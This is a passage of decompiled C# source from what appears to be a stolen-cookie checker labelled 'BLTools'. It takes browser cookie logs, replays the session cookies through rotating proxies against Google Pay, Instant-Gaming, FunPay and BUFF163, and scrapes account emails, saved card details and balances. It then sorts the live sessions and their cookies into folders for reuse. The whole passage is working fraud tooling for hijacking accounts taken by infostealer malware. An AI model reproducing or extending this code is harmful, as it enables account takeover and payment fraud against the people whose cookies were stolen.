						httpRequest.AllowAutoRedirect = true;
						string text3 = httpRequest.Get("https://pay.google.com/gp/w/u/0/home/paymentmethods", null).ToString();
						if (text3.Contains("data:[\"ALFTW") && text3.Contains("https://accounts.google.com/Logout"))
						{
							string text4 = this.resfold + "\\GooglePay";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string email = string.Empty;
							if (text3.Contains("\"oPEP7c\":\""))
							{
								email = MainWindow.Pars(text3, "\"oPEP7c\":\"", "\"", 0);
							}
							string text5 = string.Empty;
							if (text3.Contains("data:[\"ALFTW"))
							{
								text5 = MainWindow.Pars(text3, "data:[\"ALFTW", "\"", 0);
								text5 = "ALFTW" + text5.Replace("\\u003d\\u003d", "%3D").Replace("+", "%2B").Replace("/", "%2F");
							}
							httpRequest.Referer = "https://pay.google.com/gp/w/u/0/home/paymentmethods";
							text3 = httpRequest.Post("https://payments.google.com/payments/u/0/payment_methods?tc=35&wst=1623884460143&cst=1623884460160&si=3400117699409835&sri=2&ipi=6tr41s4lggix&hostOrigin=aHR0cHM6Ly9wYXkuZ29vZ2xlLmNvbQ..&origin=https%3A%2F%2Fpay.google.com&mm=e&hl=ru&style=%3Apc%3D%23fff%3Btn%3Dpc%3Bnav%3DPT%3Bm2_o&cn=%24p_hubzzjnuecww0", "ebp=" + text5, "application/x-www-form-urlencoded").ToString();
							string text6 = string.Empty;
							int ccount = 0;
							string[] array4 = text3.Substrings("<div class=\"b3-instrument-details-header\">", "<div class=\"b3id-image-with-caption b3-image-with-caption b3-instrument-details-image-container\">", StringComparison.Ordinal);
							if (array4.Length != 0)
							{
								for (int i = 0; i < array4.Length; i++)
								{
									int ccount2 = ccount;
									ccount = ccount2 + 1;
									string text7 = string.Empty;
									string text8 = string.Empty;
									string text9 = string.Empty;
									if (array4[i].Contains("<div class=\"b3id-instrument-details-label b3-instrument-details-label\">"))
									{
										text7 = MainWindow.Pars(array4[i], "<div class=\"b3id-instrument-details-label b3-instrument-details-label\">", "</div>", 0);
									}
									else
									{
										text7 = "Not Found";
									}
									if (array4[i].Contains("<div class=\"b3id-info-message-component b3-info-message-component b3-info-message-detail-info-non-header b3id-instrument-details-description\" data-info-message=\"[&quot;"))
									{
										text8 = MainWindow.Pars(array4[i], "<div class=\"b3id-info-message-component b3-info-message-component b3-info-message-detail-info-non-header b3id-instrument-details-description\" data-info-message=\"[&quot;", "&quot;", 0);
									}
									else
									{
										text8 = "Exp Not Found";
									}
									if (array4[i].Contains("<div class=\"b3-instrument-details-alert-message\"><span class=\"b3id-alert-label b3-instrument-details-alert-text-warning\">"))
									{
										text9 = MainWindow.Pars(array4[i], "<div class=\"b3-instrument-details-alert-message\"><span class=\"b3id-alert-label b3-instrument-details-alert-text-warning\">", "</span>", 0);
									}
									else
									{
										text9 = "OK";
									}
									text6 = string.Concat(new string[]
									{
										text6,
										text7,
										" [",
										text8,
										"] [",
										text9,
										"]\r\n"
									});
								}
							}
							else
							{
								text6 = "CreditCards Not found\r\n";
							}
							if (this.soft)
							{
								if (ccount > 0)
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[GooglePay] : Email: ",
											email,
											" | CreditCards: ",
											ccount.ToString(),
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.gpay_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											ccount.ToString(),
											"cc] [",
											email,
											"] ",
											folder
										}));
										string text10 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\[",
											ccount.ToString(),
											"cc] [",
											email,
											"] ",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text10))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text10);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text10,
											"\\[",
											ccount.ToString(),
											" cc] [",
											email,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											email,
											"\r\n-----CreditCards (",
											ccount.ToString(),
											")-----\r\n",
											text6,
											"---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\CreditCards"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\CreditCards");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\CreditCards\\[",
										ccount.ToString(),
										" cc] [",
										email,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n-----CreditCards (",
										ccount.ToString(),
										")-----\r\n",
										text6,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\CreditCards.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n-----CreditCards (",
										ccount.ToString(),
										")-----\r\n",
										text6,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoCreditCards.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										email,
										"\r\n-----CreditCards (",
										ccount.ToString(),
										")-----\r\n",
										text6,
										"---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text11 = this.resfold + "\\GooglePay Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text11))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text11);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text11,
									"\\[",
									ccount.ToString(),
									" cc] [",
									email,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.gpayCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000033 RID: 51 RVA: 0x0002A8E0 File Offset: 0x00028AE0
		private string InstantGamingChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("instant-gaming.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.ig_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("auto") && !httpRequest.Cookies.ContainsKey("_uetvid") && !httpRequest.Cookies.ContainsKey("_uetsid") && !httpRequest.Cookies.ContainsKey("fbsr_252070411609330") && !httpRequest.Cookies.ContainsKey("PHPSESSID"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						string text3 = httpRequest.Get("https://www.instant-gaming.com/en/my-credits/", null).ToString();
						if (text3.Contains("<a class=\"ig-logout-submit ig-logged-link ig-logged-link-logout\""))
						{
							string text4 = this.resfold + "\\Instant-Gaming";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string login = MainWindow.Pars(text3, "'email': '", "'", 0);
							string balance = MainWindow.Pars(text3, "ewallet: ", ",", 0);
							string cur = MainWindow.Pars(text3, "'currency': '", "'", 0);
							if (balance == "0.00" || balance == "0" || balance == "0,00" || balance == "")
							{
								balance = "0.00";
							}
							if (this.soft)
							{
								if (balance == "0.00")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										login,
										" | Balance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[Instant-Gaming] : Balance: ",
											balance,
											" ",
											cur,
											" | Email: ",
											login,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.ig_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										string text5 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text5))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text5);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text5,
											"\\[",
											balance,
											" ",
											cur,
											"] [",
											login,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nEmail: ",
											login,
											" | Balance: ",
											balance,
											" ",
											cur,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\[",
										balance,
										" ",
										cur,
										"] [",
										login,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										login,
										" | Balance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nEmail: ",
										login,
										" | Balance: ",
										balance,
										" ",
										cur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text6 = this.resfold + "\\Instant-Gaming Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text6))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text6);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text6,
									"\\[",
									balance,
									" ",
									cur,
									"] [",
									login,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.igCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000034 RID: 52 RVA: 0x0002B4EC File Offset: 0x000296EC
		private string FunpayChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains("funpay.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.funpay_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("golden_key") && !httpRequest.Cookies.ContainsKey("PHPSESSID"))
						{
							result = "false";
							break;
						}
						httpRequest.AllowAutoRedirect = true;
						string text3 = httpRequest.Get("https://funpay.com/account/balance", null).ToString();
						if (text3.Contains("/account/logout?token=") || text3.Contains("<span class=\"balances-value\">"))
						{
							string text4 = this.resfold + "\\FunPay";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4);
							}
							string[] array4 = text3.Substrings("<span class=\"balances-value\">", "</span>", StringComparison.Ordinal);
							string balancerub = string.Empty;
							string balanceusd = string.Empty;
							string balanceeur = string.Empty;
							if (array4[0] != "")
							{
								balancerub = array4[0];
							}
							else
							{
								balancerub = "0 ₽";
							}
							if (array4[1] != "")
							{
								balanceusd = array4[1];
							}
							else
							{
								balanceusd = "0 $";
							}
							if (array4[2] != "")
							{
								balanceeur = array4[2];
							}
							else
							{
								balanceeur = "0 €";
							}
							string text5 = MainWindow.Pars(text3, "<a href=\"https://funpay.com/users/", "/", 0);
							if (this.soft)
							{
								if (balancerub == "0 ₽" && balanceusd == "0 $" && balanceeur == "0 €")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\NoBalance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balancerub,
										" | ",
										balanceusd,
										" | ",
										balanceeur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								else
								{
									base.Dispatcher.Invoke(new MethodInvoker(delegate()
									{
										System.Windows.Controls.TextBox textBox = this.textBox11;
										textBox.Text = string.Concat(new string[]
										{
											textBox.Text,
											"[FunPay] : Balance: ",
											balancerub,
											" | ",
											balanceusd,
											" | ",
											balanceeur,
											"\r\n"
										});
									}), Array.Empty<object>());
									if (MainWindow.funpay_sfl)
									{
										this.DirectoryCopy(foldercopy.Replace(foldername, "\\" + folder), string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder
										}));
										string text6 = string.Concat(new string[]
										{
											this.PathToFolder,
											"\\",
											text4,
											"\\[BLTools] Full Logs\\",
											folder,
											"\\[BLTools] CheCkeR"
										});
										if (!Alphaleonis.Win32.Filesystem.Directory.Exists(text6))
										{
											Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(text6);
										}
										Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
										{
											text6,
											"\\[",
											balancerub,
											"] [",
											balanceusd,
											"] [",
											balanceeur,
											"] [",
											text5,
											"].txt"
										}), string.Concat(new string[]
										{
											link,
											"\r\nBalance: ",
											balancerub,
											" | ",
											balanceusd,
											" | ",
											balanceeur,
											"\r\n---------------------------\r\n",
											text,
											"---------------------------\r\n\r\n"
										}));
									}
									if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text4 + "\\Balance"))
									{
										Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text4 + "\\Balance");
									}
									Alphaleonis.Win32.Filesystem.File.AppendAllText(string.Concat(new string[]
									{
										this.PathToFolder,
										"\\",
										text4,
										"\\Balance\\[",
										balancerub,
										"] [",
										balanceusd,
										"] [",
										balanceeur,
										"] [",
										text5,
										"].txt"
									}), string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balancerub,
										" | ",
										balanceusd,
										" | ",
										balanceeur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text4 + "\\Balance.txt", string.Concat(new string[]
									{
										link,
										"\r\nBalance: ",
										balancerub,
										" | ",
										balanceusd,
										" | ",
										balanceeur,
										"\r\n---------------------------\r\n",
										text,
										"---------------------------\r\n\r\n"
									}));
								}
								string text7 = this.resfold + "\\FunPay Cookies";
								if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text7))
								{
									Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text7);
								}
								Alphaleonis.Win32.Filesystem.File.WriteAllText(string.Concat(new string[]
								{
									this.PathToFolder,
									"\\",
									text7,
									"\\[",
									balancerub,
									"] [",
									balanceusd,
									"] [",
									balanceeur,
									"] [",
									text5,
									"].txt"
								}), text);
							}
							this.cookiesCounter++;
							this.valideCounter++;
							this.funpayCounter++;
							result = "true";
							break;
						}
						this.cookiesCounter++;
						result = "false";
						break;
					}
				}
				catch (HttpException ex)
				{
					if (ex.Status.ToString().Contains("Status code: 401") || ex.Status.ToString().Contains("Status code: 413") || ex.Status.ToString().Contains("Status code: 403"))
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					this.errorCounter++;
					if (num == this.errcount)
					{
						this.cookiesCounter++;
						result = "false";
						break;
					}
					num++;
					if (proxy != "")
					{
						proxy = this.proxyList[MainWindow.Random.Next(0, this.proxyList.Count)];
					}
				}
			}
			return result;
		}

		// Token: 0x06000035 RID: 53 RVA: 0x0002C148 File Offset: 0x0002A348
		private string BuffChecker(string link, string proxy, string folder, string filename, string foldercopy, string foldername)
		{
			int num = 0;
			string result;
			for (;;)
			{
				try
				{
					using (HttpRequest httpRequest = new HttpRequest())
					{
						switch (MainWindow.GT)
						{
						case MainWindow.GetType.HTTP:
						{
							string[] array = proxy.Split(new char[]
							{
								':'
							});
							HttpProxyClient httpProxyClient = HttpProxyClient.Parse(array[0] + ":" + array[1]);
							if (this.upproxy)
							{
								httpProxyClient.Username = array[2];
								httpProxyClient.Password = array[3];
							}
							httpRequest.Proxy = httpProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS4:
						{
							string[] array2 = proxy.Split(new char[]
							{
								':'
							});
							Socks4ProxyClient socks4ProxyClient = Socks4ProxyClient.Parse(array2[0] + ":" + array2[1]);
							if (this.upproxy)
							{
								socks4ProxyClient.Username = array2[2];
								socks4ProxyClient.Password = array2[3];
							}
							httpRequest.Proxy = socks4ProxyClient;
							break;
						}
						case MainWindow.GetType.SOCKS5:
						{
							string[] array3 = proxy.Split(new char[]
							{
								':'
							});
							Socks5ProxyClient socks5ProxyClient = Socks5ProxyClient.Parse(array3[0] + ":" + array3[1]);
							if (this.upproxy)
							{
								socks5ProxyClient.Username = array3[2];
								socks5ProxyClient.Password = array3[3];
							}
							httpRequest.Proxy = socks5ProxyClient;
							break;
						}
						}
						httpRequest.ConnectTimeout = this.timeoutcnt;
						string[] source = Alphaleonis.Win32.Filesystem.File.ReadAllLines(link);
						if (this.ck)
						{
							source = (from x in source
							select x + "\t").ToArray<string>();
						}
						if (this.soft)
						{
							httpRequest.Cookies = new CookieDictionary(false);
							httpRequest.SslProtocols = SslProtocols.Tls12;
							httpRequest.KeepAlive = true;
							httpRequest.IgnoreProtocolErrors = true;
							httpRequest.UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:96.0) Gecko/20100101 Firefox/96.0";
						}
						string text = string.Empty;
						if (this.soft)
						{
							foreach (string text2 in source.Distinct<string>())
							{
								try
								{
									if (text2.Contains("\t") && text2.Contains(".") && text2.Contains("/") && text2.Split(new char[]
									{
										'\t'
									})[0].Contains(".163.com") && !httpRequest.Cookies.ContainsKey(text2.Split(new char[]
									{
										'\t'
									})[5]))
									{
										httpRequest.Cookies.Add(text2.Split(new char[]
										{
											'\t'
										})[5], text2.Split(new char[]
										{
											'\t'
										})[6]);
										if (MainWindow.buff_t)
										{
											double num2 = this.ConvertToUnixTimestamp(this.timestp);
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												num2.ToString(),
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
										else
										{
											text = string.Concat(new string[]
											{
												text,
												text2.Split(new char[]
												{
													'\t'
												})[0],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[1],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[2],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[3],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[4],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[5],
												"\t",
												text2.Split(new char[]
												{
													'\t'
												})[6],
												"\r\n"
											});
										}
									}
								}
								catch (Exception)
								{
								}
							}
						}
						if (!httpRequest.Cookies.ContainsKey("csrf_token") && !httpRequest.Cookies.ContainsKey("Device-Id") && !httpRequest.Cookies.ContainsKey("remember_me") && !httpRequest.Cookies.ContainsKey("session") && !httpRequest.Cookies.ContainsKey("NTES_YD_SESS"))
						{
							result = "false";
							break;
						}
						string text3 = string.Empty;
						if (httpRequest.Cookies.ToString().Contains("remember_me="))
						{
							text3 = MainWindow.Pars(httpRequest.Cookies.ToString(), "remember_me=", "|", 0);
						}
						httpRequest.AllowAutoRedirect = true;
						string text4 = httpRequest.Get("https://buff.163.com/api/asset/get_brief_asset/", null).ToString();
						if (text4.Contains("\"code\": \"OK\""))
						{
							string text5 = this.resfold + "\\BUFF163";
							if (!Alphaleonis.Win32.Filesystem.Directory.Exists(this.PathToFolder + "\\" + text5))
							{
								Alphaleonis.Win32.Filesystem.Directory.CreateDirectory(this.PathToFolder + "\\" + text5);
							}
							string alipay = string.Empty;
							string cash = string.Empty;
							string frozen = string.Empty;
							if (text4.Contains("\"alipay_amount\": \""))
							{
								alipay = "¥ " + MainWindow.Pars(text4, "\"alipay_amount\": \"", "\"", 0);
							}
							else
							{
								alipay = "¥ 0";
							}
							if (text4.Contains("\"cash_amount\": \""))
							{
								cash = "¥ " + MainWindow.Pars(text4, "\"cash_amount\": \"", "\"", 0);
							}
							else
							{
								cash = "¥ 0";
							}
							if (text4.Contains("\"frozen_amount\": \""))
							{
								frozen = "¥ " + MainWindow.Pars(text4, "\"frozen_amount\": \"", "\"", 0);
							}
							else
							{
								frozen = "¥ 0";
							}
							if (this.soft)
							{
								if (alipay == "¥ 0" && cash == "¥ 0" && frozen == "¥ 0")
								{
									Alphaleonis.Win32.Filesystem.File.AppendAllText(this.PathToFolder + "\\" + text5 + "\\NoBalance.txt", string.Concat(new string[]
									{
